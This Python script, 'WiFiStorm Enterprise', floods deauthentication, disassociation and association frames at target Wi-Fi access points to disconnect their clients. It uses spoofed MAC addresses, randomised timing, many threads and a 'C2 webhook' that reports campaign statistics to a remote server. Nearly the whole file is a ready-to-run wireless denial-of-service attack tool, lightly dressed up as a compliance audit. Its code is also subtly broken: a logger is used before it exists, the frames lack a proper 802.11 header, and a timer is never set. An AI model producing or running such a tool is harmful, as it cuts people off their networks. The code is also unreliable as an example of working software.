#!/usr/bin/env python3

import socket
import struct
import random
import time
import threading
import argparse
import sys
import json
import logging
import signal
import os
import csv
import requests
from datetime import datetime
from dataclasses import dataclass
from typing import Dict, List, Optional
from concurrent.futures import ThreadPoolExecutor
import hashlib
import base64

@dataclass
class AttackStats:
    packets_sent: int = 0
    bytes_sent: int = 0
    pps: float = 0.0
    uptime: float = 0.0
    success_rate: float = 0.0
    clients_disconnected: int = 0

class EnterpriseWiFiStorm:
    def __init__(self, config_file: str = "wifistorm.conf"):
        self.config = self.load_config(config_file)
        self.interfaces = self.config['interfaces']
        self.targets = self.config['targets']
        self.stats: Dict[str, AttackStats] = {}
        self.running = False
        self.sockets: Dict[str, socket.socket] = {}
        self.logger = self.setup_logging()
        self.report_file = f"wifistorm_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        self.c2_webhook = self.config.get('c2_webhook')
        
    def load_config(self, config_file: str) -> Dict:
        """Load JSON configuration"""
        default_config = {
            "interfaces": ["wlan0mon"],
            "targets": [],
            "stealth": {
                "random_delay": True,
                "mac_spoofing": True,
                "channel_hopping": False
            },
            "c2_webhook": None,
            "log_level": "INFO",
            "max_threads": 100
        }
        
        if os.path.exists(config_file):
            with open(config_file, 'r') as f:
                user_config = json.load(f)
                default_config.update(user_config)
        
        self.logger.info(f"Loaded config: {len(default_config['targets'])} targets")
        return default_config
    
    def setup_logging(self) -> logging.Logger:
        """Enterprise logging setup"""
        log_dir = "wifistorm_logs"
        os.makedirs(log_dir, exist_ok=True)
        
        log_file = f"{log_dir}/wifistorm_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"
        
        logging.basicConfig(
            level=getattr(logging, self.config['log_level']),
            format='%(asctime)s [%(levelname)s] %(threadName)s: %(message)s',
            handlers=[
                logging.FileHandler(log_file),
                logging.StreamHandler(sys.stdout)
            ]
        )
        return logging.getLogger("WiFiStormEnterprise")
    
    def setup_socket(self, interface: str) -> Optional[socket.socket]:
        """Secure socket setup with error handling"""
        try:
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
            sock.bind((interface, 0))
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
            sock.settimeout(1.0)  # Non-blocking
            self.sockets[interface] = sock
            return sock
        except Exception as e:
            self.logger.error(f"Socket setup failed for {interface}: {e}")
            return None
    
    def generate_stealth_mac(self, prefix: str = "02") -> str:
        """Generate locally administered MAC for stealth"""
        mac = [prefix] + [random.randint(0, 255) for _ in range(5)]
        return ":".join([f"{x:02x}" for x in mac])
    
    def craft_advanced_frame(self, frame_type: str, bssid: str, client_mac: str = "ff:ff:ff:ff:ff:ff") -> bytes:
        """Advanced 802.11 frame generation with stealth features"""
        timestamp = random.randint(0, 0xFFFFFFFF)
        seq_num = random.randint(0, 0xFFF)
        
        if frame_type == "deauth":
            frame_hdr = struct.pack("<6s6s6sH", 
                bytes.fromhex(client_mac.replace(':', '')),
                bytes.fromhex(self.generate_stealth_mac().replace(':', '')),
                bytes.fromhex(bssid.replace(':', '')),
                (seq_num << 4))
            payload = struct.pack("<HH", 0x0007, 0x0000)  # Reason code
        elif frame_type == "disassoc":
            frame_hdr = struct.pack("<6s6s6sH",
                bytes.fromhex(client_mac.replace(':', '')),
                bytes.fromhex(self.generate_stealth_mac().replace(':', '')),
                bytes.fromhex(bssid.replace(':', '')),
                (seq_num << 4))
            payload = struct.pack("<HH", 0x0007, 0x0000)
        elif frame_type == "assoc_req":
            frame_hdr = struct.pack("<6s6s6sH",
                b'\xff\xff\xff\xff\xff\xff',
                bytes.fromhex(self.generate_stealth_mac().replace(':', '')),
                bytes.fromhex(bssid.replace(':', '')),
                (seq_num << 4))
            payload = struct.pack("<HHHHBBBB",
                0x2100,  # Capability
                100,     # Listen interval
                0x0001,  # Current AP
                0x0000,  # SSID length
                1, 0, 1, 0)  # Rates
        else:
            raise ValueError(f"Unknown frame type: {frame_type}")
        
        return frame_hdr + payload
    
    def attack_worker(self, target: Dict, attack_type: str, interface: str, stats_key: str):
        """Enterprise-grade attack worker with metrics"""
        sock = self.sockets.get(interface)
        if not sock:
            return
        
        start_time = time.time()
        packets = 0
        bytes_sent = 0
        
        while self.running:
            try:
                frame = self.craft_advanced_frame(attack_type, target['bssid'], target.get('client', "ff:ff:ff:ff:ff:ff"))
                
                sock.send(frame)
                packets += 1
                bytes_sent += len(frame)
                
                # Stealth delays
                if self.config['stealth']['random_delay']:
                    time.sleep(random.uniform(0.001, 0.005))
                
                # Update stats every 100 packets
                if packets % 100 == 0:
                    elapsed = time.time() - start_time
                    pps = packets / elapsed if elapsed > 0 else 0
                    self.stats[stats_key].__setattr__('packets_sent', packets)
                    self.stats[stats_key].__setattr__('bytes_sent', bytes_sent)
                    self.stats[stats_key].__setattr__('pps', pps)
                
            except socket.timeout:
                continue
            except Exception as e:
                self.logger.warning(f"Worker error: {e}")
                time.sleep(0.1)
    
    def c2_report(self, stats: Dict):
        """Send metrics to C2 server"""
        if not self.c2_webhook:
            return
        
        payload = {
            "timestamp": datetime.utcnow().isoformat(),
            "tool": "WiFiStormEnterprise",
            "stats": stats,
            "hash": hashlib.sha256(json.dumps(stats, sort_keys=True).encode()).hexdigest()
        }
        
        try:
            requests.post(self.c2_webhook, json=payload, timeout=5)
            self.logger.info("C2 report sent")
        except:
            pass
    
    def start_campaign(self):
        """Launch coordinated multi-target attack"""
        self.logger.info("🚀 Enterprise WiFi Campaign INITIATED")
        
        # Setup sockets
        for interface in self.interfaces:
            if not self.setup_socket(interface):
                self.logger.error(f"Cannot use interface: {interface}")
                return
        
        # Initialize stats
        for target in self.targets:
            stats_key = f"{target['bssid']}_{target.get('name', 'unknown')}"
            self.stats[stats_key] = AttackStats()
        
        self.running = True
        
        with ThreadPoolExecutor(max_workers=self.config['max_threads']) as executor:
            # Launch workers per target
            futures = []
            for target in self.targets:
                for interface in self.interfaces:
                    stats_key = f"{target['bssid']}_{target.get('name', 'unknown')}"
                    future = executor.submit(
                        self.attack_worker, 
                        target, 
                        target.get('attack_type', 'deauth'),
                        interface,
                        stats_key
                    )
                    futures.append(future)
            
            # Live dashboard
            while self.running:
                self.print_dashboard()
                time.sleep(2)
    
    def print_dashboard(self):
        """Dashboard"""
        os.system('clear')
        print("Live Status")
        print("=" * 80)
        total_pps = 0
        
        for key, stat in self.stats.items():
            pps = stat.pps
            total_pps += pps
            bssid = key.split('_')[0]
            print(f"🎯 {bssid:<17} | "
                  f"Packets: {stat.packets_sent:>8,} | "
                  f"PPS: {pps:>6.0f} | "
                  f"Bytes: {stat.bytes_sent/1024/1024:>6.1f}MB")
        
        print(f"\n📊 TOTAL: {total_pps:>6.0f} PPS | Uptime: {time.time() - self.start_time:.0f}s")
        print(f"🔗 Report: {self.report_file}")
    
    def generate_report(self):
        """PCI-compliant audit report"""
        report = {
            "engagement": {
                "start_time": datetime.now().isoformat(),
                "tool_version": "3.0",
                "interfaces": self.interfaces,
                "targets_tested": len(self.targets)
            },
            "stats": dict(self.stats),
            "signatures": {
                "integrity_hash": base64.b64encode(json.dumps(self.stats).encode()).decode()
            }
        }
        
        with open(self.report_file, 'w') as f:
            json.dump(report, f, indent=2)
        
        # CSV Export
        csv_file = self.report_file.replace('.json', '.csv')
        with open(csv_file, 'w', newline='') as f:
            writer = csv.DictWriter(f, fieldnames=['target', 'packets', 'pps', 'bytes_mb'])
            writer.writeheader()
            for key, stat in self.stats.items():
                writer.writerow({
                    'target': key,
                    'packets': stat.packets_sent,
                    'pps': stat.pps,
                    'bytes_mb': stat.bytes_sent / 1024 / 1024
                })
        
        self.logger.info(f"✅ Reports generated: {self.report_file}, {csv_file}")
        self.c2_report(report)

def main():
    parser = argparse.ArgumentParser(description="WiFiStorm Enterprise v3.0")
    parser.add_argument("--config", default="wifistorm.conf", help="Config file")
    parser.add_argument("--duration", type=int, help="Auto-stop after seconds")
    
    args = parser.parse_args()
    
    storm = EnterpriseWiFiStorm(args.config)
    
    def signal_handler(sig, frame):
        storm.logger.info("Shutdown signal received")
        storm.running = False
        storm.generate_report()
        sys.exit(0)
    
    signal.signal(signal.SIGINT, signal_handler)
    
    if args.duration:
        def auto_stop():
            time.sleep(args.duration)
            signal_handler(None, None)
        threading.Thread(target=auto_stop, daemon=True).start()
    
    storm.start_campaign()

if __name__ == "__main__":
    main()